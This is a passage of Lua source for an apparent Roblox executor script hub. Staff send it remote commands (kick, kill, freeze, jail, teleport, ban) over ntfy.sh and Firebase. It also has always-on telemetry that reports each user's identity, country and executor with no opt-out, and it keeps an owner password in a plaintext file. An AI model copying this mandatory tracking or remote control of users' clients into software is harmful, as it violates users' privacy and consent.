				end)
			end
			return
		end

		local ok, rank = isStaffName(data.name)
		if not ok and Library.Adm.Refresh and os.clock() - (Library.Adm.LastSenderRefresh or -100) > 10 then
			-- sender not known as staff here (e.g. a new ADMIN whose list entry is not loaded yet): reload the admin list once
			Library.Adm.LastSenderRefresh = os.clock()
			pcall(Library.Adm.Refresh)
			ok, rank = isStaffName(data.name)
		end
		if not ok then
			return
		end

		-- a bought ADMIN can only send the features of Library.Adm.Allowed (everything else is ignored here too)
		if rank == "ADMIN" and not Library.Adm.Allowed[cmd] then
			return
		end
		if rank == "ADMIN" then
			if cmd == "vip" and (data.act == "removeall" or (data.act ~= "remove" and data.title ~= "VERIFIED" and data.title ~= "PREMIUM")) then
				return -- ADMIN can only give VERIFIED / PREMIUM (never VIP, never remove-all)
			end
			local tgt = string.lower(tostring(data.target or ""))
			if cmd == "xfx" and (tgt == "" or tgt == "all" or (tgt == "global" and data.kind ~= "nuke")) then
				return -- ADMIN effects are single-target only (except the global NUKE)
			end
			if cmd == "xfx" and tgt == "global" and data.kind == "nuke" then
				-- ADMIN nuke: once every 60 seconds per admin (also enforced here, so a modified client cannot skip it)
				Library.Adm.LastNuke = Library.Adm.LastNuke or {}
				local who = string.lower(tostring(data.name or ""))
				local nowT = os.clock()
				if Library.Adm.LastNuke[who] and nowT - Library.Adm.LastNuke[who] < 55 then
					return
				end
				Library.Adm.LastNuke[who] = nowT
			end
			if myRank == "OWNER" and tgt == myLower then
				return -- an ADMIN can never touch OWNER / CO OWNER
			end
		end

		announceCmd(data, rank) -- "USER HAS BEEN BANNED BY OWNER/ADMIN" etc. in Global Chat

		if cmd == "announce" then
			local text = clean(data.text)
			if text ~= "" then
				showAnnouncement(rank, string.sub(tostring(data.display or data.name), 1, 40), text, data.dur)
			end
		elseif cmd == "call" then
			if tonumber(data.uid) == LocalPlayer.UserId then
				return
			end
			local target = tostring(data.target or "")
			if target ~= "all" and string.lower(target) ~= myLower then
				return
			end
			if type(data.place) ~= "number" or type(data.job) ~= "string" or #data.job > 64 or data.job == "" then
				return
			end
			showCall(data)
		elseif cmd == "giveaway" then
			if tonumber(data.uid) == LocalPlayer.UserId then
				return
			end
			registerGiveaway(data, string.sub(tostring(data.display or data.name), 1, 40), rank)
		elseif cmd == "mute" then
			local target = string.lower(tostring(data.target or ""))
			if target ~= "" and target:match("^[%w_]+$") then
				Library.MutedSet[target] = data.act ~= "remove" and true or nil
				if target == myLower then
					Loader:Notify({
						Title = data.act == "remove" and "Unmuted" or "Muted",
						Content = data.act == "remove" and "You can chat again." or "An admin muted you in Global Chat.",
						Type = "Warning",
						Duration = 5,
						Force = true,
					})
				end
			end
		elseif cmd == "ban" then
			local target = string.lower(tostring(data.target or ""))
			if target ~= "" and target:match("^[%w_]+$") then
				if not (PROTECT_OWNER_BAN and Library.GetCardTitle(target) == "OWNER" and data.act ~= "remove") then
					Library.BannedSet[target] = data.act ~= "remove" and true or nil
				end
				if target == myLower and data.act ~= "remove" then
					applyBan()
				end
			end
		elseif cmd == "warn" then
			if string.lower(tostring(data.target or "")) == myLower then
				local text = clean(data.text)
				if text ~= "" then
					showWarn(rank, string.sub(tostring(data.display or data.name), 1, 40), text)
				end
			end
		elseif cmd == "bring" then
			if tonumber(data.uid) ~= LocalPlayer.UserId
				and string.lower(tostring(data.target or "")) == myLower
				and type(data.job) == "string"
				and data.job == game.JobId
			then
				showBring(data)
			end
		elseif cmd == "party" then
			if tonumber(data.uid) ~= LocalPlayer.UserId and Library.PartyStyles[tostring(data.style)] then
				Library.ShowParty(tostring(data.style), string.sub(tostring(data.display or data.name), 1, 40))
			end
		elseif cmd == "fx" then
			local kind = tostring(data.kind or "")
			if tonumber(data.uid) ~= LocalPlayer.UserId and Library.FxKinds[kind] then
				local maxLen = (kind == "countdown" and 20) or (kind == "emoji" and 3) or 60
				Library.RunFx(kind, {
					text = Library.CutText(clean(data.text), maxLen),
					secs = tonumber(data.secs),
					dur = tonumber(data.dur),
					sides = tonumber(data.sides),
					val = data.val,
				}, string.sub(tostring(data.display or data.name), 1, 40))
			end
		elseif cmd == "clearchat" then
			if Library.ChatLog then
				Library.ChatLog:Clear()
			end
		elseif cmd == "slowmode" then
			local sec = math.clamp(tonumber(data.sec) or 0, 0, 60)
			Library.ChatCooldown = sec > 0 and sec or nil
			Loader:Notify({
				Title = "Chat",
				Content = sec > 0 and ("Slow mode: " .. sec .. "s between messages.") or "Slow mode turned off.",
				Type = "Info",
				Duration = 4,
			})
		elseif cmd == "dm" then
			if string.lower(tostring(data.target or "")) == myLower then
				local text = clean(data.text)
				if text ~= "" and cardCount() < MAX_CARDS then
					local accent = Library.GetCardColor(data.name) or theme.Accent
					local _, body = buildCard(accent, "MESSAGE FROM [ VÆLOR " .. rank .. " ]", "💬", 12)
					addLabel(body, 3, text, 14, theme.Text)
					addLabel(body, 4, "— " .. string.sub(tostring(data.display or data.name), 1, 40), 11, theme.SubText)
				end
			end
		elseif cmd == "msg" then
			if tonumber(data.uid) ~= LocalPlayer.UserId then
				local text = clean(data.text)
				if text ~= "" then
					Loader:Notify({ Title = rank .. " " .. string.sub(tostring(data.display or data.name), 1, 40), Content = text, Type = "Info", Duration = 8, Force = true })
				end
			end
		elseif cmd == "poll" then
			if tonumber(data.uid) ~= LocalPlayer.UserId then
				local text = clean(data.text)
				if text ~= "" and cardCount() < MAX_CARDS then
					local pollId = data.n
					local dur = math.clamp(tonumber(data.dur) or 30, 10, 120)
					local function vote(v)
						return function(dismiss)
							dismiss()
							task.spawn(function()
								pcall(post, { c = "pollr", ref = pollId, v = v })
							end)
						end
					end
					buildIYCard("Poll", text, "Yes", "No", dur, vote("yes"), vote("no"))
				end
			end
		elseif cmd == "freeze" then
			if string.lower(tostring(data.target or "")) == myLower then
				local sec = math.clamp(math.floor(tonumber(data.sec) or 10), 3, 100)
				local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
				if root then
					freezeToken += 1
					local mine = freezeToken
					root.Anchored = true
					Loader:Notify({ Title = "Frozen", Content = "An admin froze you for " .. sec .. "s.", Type = "Warning", Duration = 4, Force = true })
					task.delay(sec, function()
						if freezeToken == mine then
							local r = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
							if r then
								r.Anchored = false
							end
						end
					end)
				end
			end
		elseif cmd == "unfreeze" then
			if string.lower(tostring(data.target or "")) == myLower then
				freezeToken += 1
				local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
				if root then
					root.Anchored = false
				end
				Loader:Notify({ Title = "Unfrozen", Content = "You can move again.", Type = "Success", Duration = 3, Force = true })
			end
		elseif cmd == "jail" then
			-- every hub user in the same server builds the cage (visual); only the target is locked inside
			local target = string.lower(tostring(data.target or ""))
			if target ~= "" and target:match("^[%w_]+$")
				and type(data.job) == "string" and data.job == game.JobId
			then
				local sec = math.clamp(math.floor(tonumber(data.sec) or 30), 10, 100)
				local plr = findPlayerByName(target)
				local root = plr and plr.Character and plr.Character:FindFirstChild("HumanoidRootPart")
				if root then
					local isMe = target == myLower
					if isMe then
						Loader:Notify({ Title = "Jail", Content = "An admin jailed you for " .. sec .. "s.", Type = "Warning", Duration = 4, Force = true })
					end
					startCage(target, root.Position, isMe, isMe, sec, isMe and function()
						Loader:Notify({ Title = "Jail", Content = "You are free.", Type = "Success", Duration = 3, Force = true })
					end or nil)
				end
			end
		elseif cmd == "unjail" then
			local target = string.lower(tostring(data.target or ""))
			if target ~= "" then
				stopCage(target)
				if target == myLower then
					Loader:Notify({ Title = "Jail", Content = "You are free.", Type = "Success", Duration = 3, Force = true })
				end
			end
		elseif cmd == "kill" then
			if string.lower(tostring(data.target or "")) == myLower then
				local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChildOfClass("Humanoid")
				if hum then
					Loader:Notify({ Title = "Admin", Content = "An admin killed you.", Type = "Warning", Duration = 3, Force = true })
					hum.Health = 0
				end
			end
		elseif cmd == "xfx" then
			-- staff effect (Gojo / Purple / Shrine / Clones / Giant / Tiny / Heaven / Blackout / Thunder)
			local kind = tostring(data.kind or "")
			local who = string.lower(tostring(data.target or ""))
			local forMe = who == myLower
			local forAll = who == "all"
				and Library.RemoteFxAllKinds and Library.RemoteFxAllKinds[kind]
				and type(data.job) == "string" and data.job == game.JobId
			-- ALL SERVERS: every hub user in every server (no server check)
			local forGlobal = who == "global" and Library.RemoteFxAllKinds and Library.RemoteFxAllKinds[kind]
			if (forMe or forAll or forGlobal) and Library.RunRemoteFx
				and Library.RemoteFxKinds and Library.RemoteFxKinds[kind]
			then
				if kind == "thunder" then
					Loader:Notify({ Title = "Admin", Content = "Thunder strike incoming...", Type = "Warning", Duration = 3, Force = true })
				end
				task.spawn(function()
					pcall(Library.RunRemoteFx, kind, { sec = data.sec, uid = data.uid, count = data.count, hx = data.hx, hy = data.hy, hz = data.hz, remote = true })
				end)
			end
		elseif cmd == "backrooms" then
			if string.lower(tostring(data.target or "")) == myLower then
				local sec = math.clamp(math.floor(tonumber(data.sec) or 30), 10, 100)
				sendToBackrooms(sec, data.display or data.name)
			end
		elseif cmd == "unbackrooms" then
			if string.lower(tostring(data.target or "")) == myLower then
				leaveBackrooms()
			end
		elseif cmd == "ragdoll" then
			if string.lower(tostring(data.target or "")) == myLower then
				local sec = math.clamp(math.floor(tonumber(data.sec) or 8), 3, 100)
				ragToken += 1
				local mine = ragToken
				setRagdoll(true)
				Loader:Notify({ Title = "Ragdoll", Content = "An admin ragdolled you for " .. sec .. "s.", Type = "Warning", Duration = 4, Force = true })
				task.delay(sec, function()
					if ragToken == mine then
						setRagdoll(false)
					end
				end)
			end
		elseif cmd == "unragdoll" then
			if string.lower(tostring(data.target or "")) == myLower then
				ragToken += 1
				setRagdoll(false)
			end
		elseif cmd == "sit" then
			if tonumber(data.uid) ~= LocalPlayer.UserId
				and string.lower(tostring(data.target or "")) == myLower
				and type(data.job) == "string"
				and data.job == game.JobId
			then
				local x, y, z = tonumber(data.x), tonumber(data.y), tonumber(data.z)
				local lx, lz = tonumber(data.lx) or 0, tonumber(data.lz) or -1
				if x and y and z and math.abs(x) < 100000 and math.abs(y) < 100000 and math.abs(z) < 100000 then
					local char = LocalPlayer.Character
					local root = char and char:FindFirstChild("HumanoidRootPart")
					local hum = char and char:FindFirstChildOfClass("Humanoid")
					if root and hum then
						local look = Vector3.new(lx, 0, lz)
						look = look.Magnitude > 0.1 and look.Unit or Vector3.new(0, 0, -1)
						local admin = Vector3.new(x, y, z)
						local spot = admin + look * 5 + Vector3.new(0, 3, 0)
						root.CFrame = CFrame.lookAt(spot, Vector3.new(x, spot.Y, z))
						task.wait(0.1)
						hum.Sit = true
						Loader:Notify({ Title = "Sit", Content = "You were made to sit in front of " .. string.sub(tostring(data.display or data.name), 1, 40) .. ".", Type = "Info", Duration = 3, Force = true })
					end
				end
			end
		elseif cmd == "respawn" then
			if string.lower(tostring(data.target or "")) == myLower then
				local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChildOfClass("Humanoid")
				if hum then
					Loader:Notify({ Title = "Respawn", Content = "An admin respawned you.", Type = "Warning", Duration = 3, Force = true })
					hum.Health = 0
				end
			end
		elseif cmd == "rejoin" then
			if string.lower(tostring(data.target or "")) == myLower then
				Loader:Notify({ Title = "Rejoin", Content = "An admin asked you to rejoin...", Type = "Warning", Duration = 3, Force = true })
				task.delay(1.5, function()
					pcall(function()
						if #InfoPlayers:GetPlayers() <= 1 then
							InfoTeleport:Teleport(game.PlaceId, LocalPlayer)
						else
							InfoTeleport:TeleportToPlaceInstance(game.PlaceId, game.JobId, LocalPlayer)
						end
					end)
				end)
			end
		elseif Library.Adm.Troll and Library.Adm.Troll[cmd] then
			if string.lower(tostring(data.target or "")) == myLower then
				pcall(Library.Adm.Troll[cmd], data, rank)
			end
		elseif cmd == "kick" then
			if string.lower(tostring(data.target or "")) == myLower then
				Loader:Notify({ Title = "Kicked", Content = "You were kicked by " .. rank .. ".", Type = "Error", Duration = 3, Force = true })
				task.delay(1.5, function()
					pcall(function()
						LocalPlayer:Kick("Kicked by VÆLOR " .. rank)
					end)
				end)
			end
		elseif cmd == "tagvis" then
			local r = tostring(data.rank or "")
			if r == "OWNER" or r == "ADMIN" then
				Library.TagHidden[r] = data.hidden == true or nil
				if Library.RefreshTags then
					Library.RefreshTags()
				end
			end
		elseif cmd == "admin" then
			task.spawn(Library.Adm.Refresh) -- always re-read Firebase /admins, the payload itself is never trusted
		elseif cmd == "vip" then
			if data.act == "removeall" then
				local hadVip = Library.VipSet[myLower]
				Library.VipSet = {} -- VERIFIED / PREMIUM stay
				if hadVip then
					Loader:Notify({ Title = "VIP", Content = "Your VIP title was removed.", Type = "Warning", Duration = 5, Force = true })
				end
				if Library.RefreshTags then
					Library.RefreshTags()
				end
				return
			end
			local target = string.lower(tostring(data.target or ""))
			if target == "" or not target:match("^[%w_]+$") then
				return
			end
			if data.act == "remove" then
				Library.VipSet[target] = nil
				Library.TitleSets.VERIFIED[target] = nil
				Library.TitleSets.PREMIUM[target] = nil
				if target == myLower then
					Loader:Notify({ Title = "Title", Content = "Your title was removed.", Type = "Warning", Duration = 5, Force = true })
				end
			else
				local tl = data.title == "VERIFIED" and "VERIFIED" or (data.title == "PREMIUM" and "PREMIUM" or nil)
				Library.VipSet[target] = nil
				Library.TitleSets.VERIFIED[target] = nil
				Library.TitleSets.PREMIUM[target] = nil
				if tl then
					Library.TitleSets[tl][target] = true
				else
					Library.VipSet[target] = true
				end
				if target == myLower then
					Loader:Notify({ Title = tl or "VIP", Content = "You received the " .. (tl or "VIP") .. " title!", Type = "Success", Duration = 6, Force = true })
				end
			end
			if Library.RefreshTags then
				pcall(Library.RefreshTags)
			end
		end
	end

	local function pollCommands()
		local ok, res = pcall(httpRequest, {
			Url = CMD_URL .. "/json?poll=1&since=" .. tostring(sinceValue),
			Method = "GET",
		})
		if not ok or type(res) ~= "table" or type(res.Body) ~= "string" then
			return
		end
		local maxTime = 0
		for line in string.gmatch(res.Body, "[^\r\n]+") do
			local okLine, event = pcall(InfoHttp.JSONDecode, InfoHttp, line)
			if okLine and type(event) == "table" and event.event == "message" and type(event.message) == "string" then
				local t = tonumber(event.time) or 0
				if t > maxTime then
					maxTime = t
				end
				local okMsg, data = pcall(InfoHttp.JSONDecode, InfoHttp, event.message)
				if okMsg and type(data) == "table" and data.k == CMD_KEY then
					local id = tostring(data.n or event.id)
					if not seen[id] then
						seen[id] = true
						-- first poll only loads old history (so old announcements/calls never pop up)
						if not firstPoll then
							pcall(handle, data)
						end
					end
				end
			end
		end
		if maxTime > 0 then
			sinceValue = maxTime
		end
		firstPoll = false
	end

	-- [v8] ONE WebSocket connection = instant commands, zero polling requests (no 429).
	local wsOk = false
	local function startWS()
		local WS = (getgenv and (getgenv().WebSocket or getgenv().websocket)) or WebSocket
		if not WS or not WS.connect then return false end
		local okC, sock = pcall(WS.connect, "wss://ntfy.sh/vaelor-hub-admin-cmd-v1/ws")
		if not okC or not sock then return false end
		wsOk = true
		pcall(function()
			sock.OnMessage:Connect(function(raw)
				local okE, event = pcall(InfoHttp.JSONDecode, InfoHttp, raw)
				if okE and type(event) == "table" and event.event == "message" and type(event.message) == "string" then
					local okM, data = pcall(InfoHttp.JSONDecode, InfoHttp, event.message)
					if okM and type(data) == "table" and data.k == CMD_KEY then
						local id = tostring(data.n or event.id)
						if not seen[id] then
							seen[id] = true
							pcall(handle, data)
						end
					end
				end
			end)
			sock.OnClose:Connect(function() wsOk = false end)
		end)
		return true
	end

	task.spawn(function()
		if not httpRequest then
			return
		end
		pcall(pollCommands) -- loads old history once (marked seen, never replayed)
		pcall(startWS)
		local sinceBackup = 0
		while cmdActive and not Loader._destroyed do
			if not wsOk then
				pcall(pollCommands)
				pcall(startWS)
			else
				-- the WebSocket can die silently (no OnClose): a slow backup poll still delivers announcements / calls.
				-- Already handled messages are skipped through `seen`, so nothing shows twice.
				sinceBackup += CMD_POLL
				if sinceBackup >= 15 then
					sinceBackup = 0
					pcall(pollCommands)
				end
			end
			task.wait(CMD_POLL)
		end
	end)

	task.spawn(function()
		if not httpRequest then
			return
		end
		while cmdActive and not Loader._destroyed do
			pcall(refreshVip)
			pcall(refreshModeration)
			pcall(Library.Adm.Refresh)
			for _ = 1, VIP_REFRESH do
				if not cmdActive or Loader._destroyed then
					return
				end
				task.wait(1)
			end
		end
	end)

	-- Target effects through Firebase (/fxq/<me>): checked every 3 seconds, so an effect sent to you always arrives.
	-- Each entry is deleted after it is read; entries older than 90 s are dropped (you were offline).
	task.spawn(function()
		if not httpRequest then
			return
		end
		while cmdActive and not Loader._destroyed do
			local okG, res = fb("GET", "/fxq/" .. myLower .. ".json")
			if okG and type(res.Body) == "string" and res.Body ~= "" and res.Body ~= "null" then
				local okJ, queue = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
				if okJ and type(queue) == "table" then
					for key, e in pairs(queue) do
						task.spawn(fb, "DELETE", "/fxq/" .. myLower .. "/" .. tostring(key) .. ".json")
						if type(e) == "table" and type(e.by) == "string" and os.time() - (tonumber(e.t) or 0) <= 90 then
							local id = tostring(e.n or key)
							if not seen[id] then
								seen[id] = true
								pcall(handle, {
									c = "xfx", kind = e.kind, sec = e.sec, count = e.count, hx = e.hx, hy = e.hy, hz = e.hz,
									target = myLower, name = e.by, display = e.display or e.by, uid = e.uid, n = id,
								})
							end
						end
					end
				end
			end
			task.wait(3)
		end
	end)

	Loader:AddCleanup(function()
		cmdActive = false
		holder:Destroy()
	end)

	-- Usage stats (username, id, game, executor, dates, executions, state) ---------------------
	-- Always on (the user cannot turn it off). Saved in Firebase under /users.
	local statsGameName = "Game " .. tostring(game.PlaceId)
	fetchGameInfo(game.PlaceId, function(info)
		statsGameName = info.Name
	end)

	local myCountry = "?"
	task.spawn(function()
		local okC, code = pcall(function()
			return game:GetService("LocalizationService"):GetCountryRegionForPlayerAsync(LocalPlayer)
		end)
		if okC and type(code) == "string" and code ~= "" then
			myCountry = string.upper(string.sub(code, 1, 3))
		end
	end)

	local function sendStats(state, isStart)
		if not httpRequest then
			return
		end
		local path = "/users/" .. LocalPlayer.UserId
		local body = {
			uid = LocalPlayer.UserId,
			name = LocalPlayer.Name,
			display = LocalPlayer.DisplayName,
			gameId = game.PlaceId,
			gameName = statsGameName,
			executor = Library.GetExecutorName(),
			country = myCountry,
			version = HUB_VERSION,
			state = state,
			last = os.time(),
		}
		if isStart then
			local okFirst, resFirst = fb("GET", path .. "/first.json")
			if okFirst and resFirst and resFirst.Body == "null" then
				body.first = os.time()
			end
			body.execs = { [".sv"] = { increment = 1 } } -- +1 execution, counted by the database
		end
		fb("PATCH", path .. ".json", body)
	end

	task.spawn(function()
		task.wait(3)
		if Loader._destroyed then
			return
		end
		sendStats("online", true)
		while cmdActive and not Loader._destroyed do
			for _ = 1, 300 do -- every 5 minutes
				if not cmdActive or Loader._destroyed then
					return
				end
				task.wait(1)
			end
			sendStats("online", false)
		end
	end)

	Loader:AddCleanup(function()
		task.spawn(sendStats, "offline", false)
	end)

	-- Staff presence: lets users see (Info tab) if OWNER / ADMIN is online, in which game, and join them.
	-- Updated every 45 seconds; users treat it as offline after 150 seconds without an update.
	if myRank == "OWNER" then
		task.spawn(function()
			local presPath = "/staffpresence/" .. myLower .. ".json"
			local function push(online)
				fb("PUT", presPath, {
					uid = LocalPlayer.UserId,
					online = online,
					t = os.time(),
					place = game.PlaceId,
					job = game.JobId,
					priv = (game.PrivateServerId ~= "") or nil,
					game = statsGameName,
				})
			end
			Loader:AddCleanup(function()
				task.spawn(push, false)
			end)
			task.wait(2)
			while cmdActive and not Loader._destroyed do
				push(true)
				for _ = 1, 45 do
					if not cmdActive or Loader._destroyed then
						return
					end
					task.wait(1)
				end
			end
		end)
	end

	-- Admin tab (only OWNER / ADMIN see it) ------------------------------------------------------
	if not isStaff then
		return
	end

	local function guard(key, keyCooldown)
		local now = os.clock()
		if now - lastSend < CMD_COOLDOWN then
			error("Wait " .. math.ceil(CMD_COOLDOWN - (now - lastSend)) .. "s before using another command.")
		end
		if key and keyCooldown and CD.byKey[key] and now - CD.byKey[key] < keyCooldown then
			error("/" .. key .. " cooldown: wait " .. math.ceil(keyCooldown - (now - CD.byKey[key])) .. "s.")
		end
		lastSend = now
		if key then
			CD.byKey[key] = now
		end
	end

	local function validUser(text)
		local name = string.lower(clean(text))
		if name == "" then
			error("Type a username first.")
		end
		if not name:match("^[%w_]+$") then
			error("Invalid username.")
		end
		return name
	end

	local function sendAnnounce(text, dur)
		text = clean(text)
		if text == "" then
			error("Write a message first.")
		end
		guard("announce", CD.announce)
		dur = ANNOUNCE_TIME -- fixed 15 seconds
		post({ c = "announce", text = text, dur = dur })
		showAnnouncement(myRank, LocalPlayer.DisplayName, text, dur)
		Loader:Notify({ Title = "Admin", Content = "Announcement sent.", Type = "Success", Duration = 2.5 })
	end

	local function sendCall(target, note)
		if game.JobId == "" then
			error("No server ID available here.")
		end
		guard()
		local callId = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		myCalls[callId] = true
		post({
			c = "call",
			n = callId,
			target = target,
			place = game.PlaceId,
			job = game.JobId,
			text = clean(note),
		})
		Loader:Notify({
			Title = "Admin",
			Content = target == "all" and "Call sent to everyone." or ("Call sent to " .. target .. "."),
			Type = "Success",
			Duration = 3,
		})
	end

	-- /verify: every hub user in this server answers over ntfy (no Firebase); after 8s the names are shown to the sender
	Library.Adm.RunVerify = function()
		if game.JobId == "" then
			error("No server ID available here.")
		end
		guard()
		local id = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		local v = { job = game.JobId, names = {}, uids = {} }
		Library.Adm.Verifies[id] = v
		post({ c = "verify", n = id, job = game.JobId })
		Loader:Notify({ Title = "Verify", Content = "Ping sent, collecting replies for 8 seconds...", Type = "Info", Duration = 3 })
		task.delay(8, function()
			Library.Adm.Verifies[id] = nil
			local text = "You" .. (#v.names > 0 and (", " .. table.concat(v.names, ", ")) or "")
			Loader:Notify({
				Title = "Verify: " .. (#v.names + 1) .. " hub user(s) in this server",
				Content = string.sub(text, 1, 300),
				Type = "Success",
				Duration = 12,
				Force = true,
			})
		end)
	end

	local function giveVip(user, days, title)
		if myRank == "ADMIN" and title ~= "VERIFIED" and title ~= "PREMIUM" then
			error("ADMIN can only give VERIFIED or PREMIUM (not VIP).")
		end
		local name = validUser(user)
		guard()
		local label = title or "VIP"
		if not saveVip(name, LocalPlayer.Name, days, title) then
			error("Could not save " .. label .. " (check your Firebase rules for /vip).")
		end
		post({ c = "vip", target = name, act = "give", title = title })
		Loader:Notify({ Title = label, Content = name .. " is now " .. label .. (days and (" for " .. days .. " days.") or " (permanent)."), Type = "Success", Duration = 4 })
	end

	local function removeVip(user)
		local name = validUser(user)
		if myRank == "ADMIN" and (Library.VipSet[name] or (Library.ChampSet and Library.ChampSet[name])) then
			error("ADMIN can only remove VERIFIED / PREMIUM titles (not VIP).")
		end
		guard()
		if not fb("DELETE", "/vip/" .. name .. ".json") then
			error("Could not remove VIP (check your Firebase rules for /vip).")
		end
		Library.VipSet[name] = nil
		Library.TitleSets.VERIFIED[name] = nil
		Library.TitleSets.PREMIUM[name] = nil
		post({ c = "vip", target = name, act = "remove" })
		if Library.RefreshTags then
			pcall(Library.RefreshTags)
		end
		Loader:Notify({ Title = "Title", Content = name .. "'s title was removed (VIP / VERIFIED / PREMIUM).", Type = "Info", Duration = 3 })
	end

	-- Effects on one target are ALSO written to Firebase /fxq/<target>/<id>; the target polls its own queue (see below)
	Library.Adm.FxQueue = function(target, payload)
		local entry = {
			n = payload.n, kind = payload.kind, sec = payload.sec, count = payload.count,
			hx = payload.hx, hy = payload.hy, hz = payload.hz,
			by = LocalPlayer.Name, display = LocalPlayer.DisplayName, uid = LocalPlayer.UserId, t = os.time(),
		}
		task.spawn(fb, "PUT", "/fxq/" .. target .. "/" .. tostring(payload.n) .. ".json", entry)
	end

	-- /admins is locked in the Firebase rules. A write only goes through if the SAME request also carries the
	-- owner password (checked by the rules, atomically). The password is typed once in the Admin panel.
	Library.Adm.Write = function(name, body)
		local okP, pw = pcall(function()
			local mem = getgenv().__VAELOR_OWNER_KEY
			if type(mem) == "string" and mem ~= "" then
				return mem
			end
			if isfile and readfile and isfile("vaelor_owner_key.txt") then
				return (string.gsub(readfile("vaelor_owner_key.txt"), "%s+", ""))
			end
		end)
		if not okP or type(pw) ~= "string" or pw == "" then
			error("Enter the Owner Password first (Admin panel > Commands > Owner Password > Save).")
		end
		fb("DELETE", "/adminAuth.json") -- clean start (anyone may delete it; it holds no secret for readers)
		local raw = '{"adminAuth":' .. InfoHttp:JSONEncode(pw) .. ',"admins/' .. name .. '":' .. (body and InfoHttp:JSONEncode(body) or "null") .. "}"
		local ok = fb("PATCH", "/.json", raw)
		fb("DELETE", "/adminAuth.json") -- always remove the password marker again
		return ok
	end

	-- ADMIN rank management: /give admin <user> [duration]   /remove admin <user>   /adminlist  (OWNER / CO OWNER only)
	Library.Adm.Give = function(user, days)
		if myRank ~= "OWNER" then
			error("Only OWNER / CO OWNER can give ADMIN.")
		end
		local name = validUser(user)
		if Library.GetCardTitle(name) == "OWNER" then
			error(name .. " is already OWNER / CO OWNER.")
		end
		guard()
		local now = os.time()
		local body = { by = LocalPlayer.Name, t = now, exp = days and (now + days * 86400) or nil }
		if not Library.Adm.Write(name, body) then
			error("Could not save ADMIN. Wrong Owner Password, or the Firebase rules are not updated yet.")
		end
		Library.AdminSet[name] = true
		Library.AdminInfo[name] = { exp = body.exp, by = LocalPlayer.Name }
		post({ c = "admin", target = name, act = "give" })
		if Library.RefreshTags then
			pcall(Library.RefreshTags)
		end
		Loader:Notify({
			Title = "ADMIN",
			Content = name .. " is now ADMIN (" .. (days and (days .. " days") or "permanent") .. "). The Admin Panel opens when they (re)execute the hub.",
			Type = "Success",
			Duration = 5,
		})
	end

	Library.Adm.Remove = function(user)
		if myRank ~= "OWNER" then
			error("Only OWNER / CO OWNER can remove ADMIN.")
		end
		local name = validUser(user)
		if Library.GetCardTitle(name) == "OWNER" then
			error("OWNER / CO OWNER cannot be removed.")
		end
		guard()
		if not Library.Adm.Write(name, nil) then
			error("Could not remove ADMIN. Wrong Owner Password, or the Firebase rules are not updated yet.")
		end
		local had = Library.AdminSet[name]
		Library.AdminSet[name] = nil
		Library.AdminInfo[name] = nil
		post({ c = "admin", target = name, act = "remove" })
		if Library.RefreshTags then
			pcall(Library.RefreshTags)
		end
		Loader:Notify({ Title = "ADMIN", Content = had and (name .. " is no longer ADMIN.") or (name .. " was not an ADMIN."), Type = "Info", Duration = 3 })
	end

	Library.Adm.List = function()
		pcall(Library.Adm.Refresh)
		local names = {}
		for n in pairs(Library.AdminSet) do
			table.insert(names, n)
		end
		table.sort(names)
		local parts, full = {}, {}
		for i, n in ipairs(names) do
			local line = n .. " (" .. Library.FormatAdminRemaining(Library.AdminInfo[n] and Library.AdminInfo[n].exp) .. ")"
			table.insert(full, line)
			if i <= 20 then
				table.insert(parts, line)
			end
		end
		local text = "OWNER: N0T_Z0RO100\nCO OWNER: rdjrnkdmf\nADMINS (" .. #names .. "): "
			.. (#names == 0 and "none" or table.concat(parts, ", ") .. (#names > 20 and (" ... +" .. (#names - 20) .. " more") or ""))
		print("[VAELOR] ADMIN LIST - total staff " .. (#names + 2) .. " (1 owner, 1 co-owner, " .. #names .. " admins)")
		for _, line in ipairs(full) do
			print("[VAELOR]   ADMIN " .. line)
		end
		Loader:Notify({ Title = "ADMIN LIST - " .. #names .. " admin(s)", Content = text, Type = "Info", Duration = 15, Force = true })
	end

	-- /give admin <user> [3|7|15|1month|3month|permanent]   (also accepts the duration first: /give admin 7 <user>)
	Library.Adm.Run = function(cmd, rest)
		local _, a, b = string.match(rest, "^(%S+)%s*(%S*)%s*(%S*)$")
		a, b = a or "", b or ""
		if a == "" then
			error("Use: /" .. cmd .. " admin <username>" .. (cmd == "give" and " [3|7|15|1month|3month|permanent]" or ""))
		end
		if cmd == "remove" then
			return Library.Adm.Remove(a)
		end
		local user, durText = a, b
		local okA = Library.ParseAdminDuration(a)
		local okB = Library.ParseAdminDuration(b)
		if string.match(a, "^%d") and okA then
			if b == "" then
				error("Missing username. Use: /give admin <username> [3|7|15|1month|3month|permanent]")
			end
			if not okB then
				user, durText = b, a -- duration was typed first: /give admin 7 username
			end
		end
		if #user < 3 then
			error("Invalid username.")
		end
		local okD, days = Library.ParseAdminDuration(durText)
		if not okD then
			error("Bad duration. Use 3, 7, 15, 1month, 3month or permanent.")
		end
		Library.Adm.Give(user, days)
	end

	local function startGiveaway(seconds)
		seconds = math.clamp(math.floor(tonumber(seconds) or 60), 10, 600)
		guard()
		local id = LocalPlayer.UserId .. "-" .. math.random(100000, 999999) .. "-" .. os.time()
		myGiveaways[id] = true
		joinedCount = 0
		if joinStat then
			joinStat:SetValue("0", theme.Success)
		end
		post({ c = "giveaway", n = id, dur = seconds })
		if Library.ChatLog then
			Library.ChatLog:AddGiveaway(LocalPlayer.DisplayName, myRank, os.clock() + seconds, nil, true)
		end
		Loader:Notify({ Title = "Giveaway", Content = "Giveaway started for " .. seconds .. "s.", Type = "Success", Duration = 3 })
		task.delay(seconds + 3, function()
			if not Loader._destroyed then
				Loader:Notify({
					Title = "Giveaway ended",
					Content = joinedCount .. " user(s) joined and received PREMIUM.",
					Type = "Success",
					Duration = 8,
					Force = true,
				})
			end
		end)
	end

	-- staff can now use every command on each other (OWNER <-> ADMIN)
	local function staffGuard(name)
		if myRank == "ADMIN" and Library.GetCardTitle(name) == "OWNER" then
			error("You cannot use this on OWNER / CO OWNER.")
		end
	end

	local function muteUser(user, on)
